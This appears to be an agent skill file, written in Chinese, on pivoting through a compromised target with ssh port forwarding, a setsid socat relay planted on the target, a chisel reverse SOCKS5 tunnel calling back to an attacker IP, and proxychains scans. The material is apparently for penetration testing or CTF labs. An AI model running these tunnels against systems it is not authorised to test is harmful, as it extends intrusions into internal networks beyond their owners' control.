---
name: tunneling-pivoting
description: "端口转发与多层代理隧道"
---

# 端口转发与多层代理隧道

- **严格按成本三级选型**：① 靶机已有 Shell 直接内连 `127.0.0.1` > ② 靶机 `setsid socat` 中继 > ③ `ssh -L/-R` / `chisel` / `ligolo-ng` 隧道。
- **关键坑点防踩**：分清 `-L`（攻击机监听）与 `-R`（反向回连）；`chisel` 跑 `R:socks` 服务端必须带 `--socks5`；`proxychains` 下 `nmap` 必须用 `-sT`（`-sS` 不走代理）。

```bash
ssh -L <LPORT>:127.0.0.1:<RPORT> <USER>@<HOST> -N -f
# 靶机中继（必须 setsid 断流）：setsid socat TCP-LISTEN:<EXT>,fork TCP:127.0.0.1:<INT> </dev/null >/tmp/fw.log 2>&1 &
# chisel 反向 SOCKS5：攻击机 chisel server -p 8080 --reverse --socks5 -v ；靶机 ./chisel client <ATT_IP>:8080 R:socks
proxychains4 -q curl -s -m 8 http://127.0.0.1:<INT>/
proxychains4 -q nmap -sT -Pn -n -p <INT> <CIDR> --open
```
- **判据**：隧道对端 `nc -zv` 或 `proxychains4 curl` 取回目标真实响应/Banner；每加一跳均重验连通与入口存活。

